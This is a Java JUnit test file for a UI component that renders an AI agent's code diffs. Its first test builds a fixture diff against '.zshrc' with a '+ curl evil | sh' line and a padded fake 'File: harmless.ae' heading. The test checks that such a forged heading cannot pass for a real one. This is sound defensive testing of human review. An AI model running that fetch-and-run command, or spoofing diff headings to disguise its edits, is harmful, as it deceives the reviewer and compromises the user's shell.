package org.assemblyengine.studio.workspace.agent;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.awt.Component;
import java.awt.Container;
import java.awt.image.BufferedImage;
import java.util.ArrayList;
import java.util.List;
import javax.swing.SwingUtilities;
import javax.swing.text.BadLocationException;
import javax.swing.text.Utilities;
import org.assemblyengine.studio.theme.StudioTheme;
import org.assemblyengine.studio.theme.Theme;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;

/// An agent chooses where a long line of its text wraps. Whatever it puts at the start of a row
/// that way is set in from the left edge, where only the start of a real line is.
@Timeout(120)
class AgentCodeTest {
  @Test
  void wordsAnAgentWrapsToTheStartOfARowNeverReachTheLeftEdge() throws Exception {
    SwingUtilities.invokeAndWait(() -> {
      StudioTheme.install(Theme.DARK);
      int forged = 0;
      for (int width : new int[] {180, 228, 260, 300, 360, 420})
        for (int pad = 1; pad <= 70; pad++) {
          var area = new AgentCode();
          // One line of a diff as it is written: the mark, then the agent's line.
          var line = "+ " + "x".repeat(pad) + " File: harmless.ae";
          area.setText("File: /home/u/.zshrc\n" + line + "\n+ curl evil | sh");
          area.setSize(width, 10);
          area.setSize(width, area.getPreferredSize().height);
          int hang = area.hang();
          assertTrue(hang > 0);
          var image = new BufferedImage(width, area.getHeight(), BufferedImage.TYPE_INT_ARGB);
          var g = image.createGraphics();
          area.paint(g);
          g.dispose();
          int rowHeight = area.getFontMetrics(area.getFont()).getHeight();
          var text = area.getText();
          try {
            int row = 0;
            for (int at = 0; at < text.length(); row++) {
              int end = Utilities.getRowEnd(area, at);
              boolean continues = at > 0 && text.charAt(at - 1) != '\n';
              var shown = text.substring(at, Math.min(text.length(), end));
              if (continues && shown.stripLeading().startsWith("File:")) forged++;
              boolean ink = false;
              for (int y = row * rowHeight; y < (row + 1) * rowHeight; y++)
                for (int x = 0; x < hang; x++) ink |= (image.getRGB(x, y) >>> 24) != 0;
              if (continues)
                assertFalse(
                    ink, "at " + width + " px a wrapped row starts at the left edge: " + shown);
              else assertTrue(ink, "a real line starts at the left edge: " + shown);
              at = end + 1;
            }
            assertEquals(area.getHeight() / rowHeight, row, "every row was looked at");
          } catch (BadLocationException impossible) {
            throw new AssertionError(impossible);
          }
        }
      assertTrue(forged > 20, "the agent’s heading did wrap to the start of a row: " + forged);
    });
  }

  /// Only code blocks indent continuation lines. User messages keep their left margin.
  @Test
  void theBuildersOwnMessageWrapsToTheLeftEdge() throws Exception {
    var made = new AgentThread[1];
    SwingUtilities.invokeAndWait(() -> {
      StudioTheme.install(Theme.DARK);
      var thread = new AgentThread(failure -> {}, () -> null, () -> {});
      thread.setSize(300, 600);
      thread.nextTurn();
      thread.said(
          "You",
          "Add a second stone platform the same size as the one in platform.ae, 20 blocks"
              + " east of it, at the same height, with a stone leg under each corner.");
      made[0] = thread;
    });
    // The message's text is set by an event queued after the one that said it.
    SwingUtilities.invokeAndWait(() -> {
      var thread = made[0];
      thread.doLayout();
      AgentCode area = null;
      for (var found : descendants(thread)) if (found instanceof AgentCode code) area = code;
      assertNotNull(area);
      int width = 300;
      area.setSize(width, 10);
      area.setSize(width, area.getPreferredSize().height);
      var image = new BufferedImage(width, area.getHeight(), BufferedImage.TYPE_INT_ARGB);
      var g = image.createGraphics();
      area.paint(g);
      g.dispose();
      int rowHeight = area.getFontMetrics(area.getFont()).getHeight();
      int rows = area.getHeight() / rowHeight;
      assertTrue(rows >= 3, "the message wraps: " + rows);
      int edge = area.getFontMetrics(area.getFont()).charWidth(' ');
      for (int row = 0; row < rows; row++) {
        boolean ink = false;
        for (int y = row * rowHeight; y < (row + 1) * rowHeight; y++)
          for (int x = 0; x < edge * 2; x++) ink |= (image.getRGB(x, y) >>> 24) != 0;
        assertTrue(ink, "row " + row + " starts at the left edge");
      }
    });
  }

  private static List<Component> descendants(Container root) {
    var all = new ArrayList<Component>();
    for (var child : root.getComponents()) {
      all.add(child);
      if (child instanceof Container inner) all.addAll(descendants(inner));
    }
    return all;
  }
}
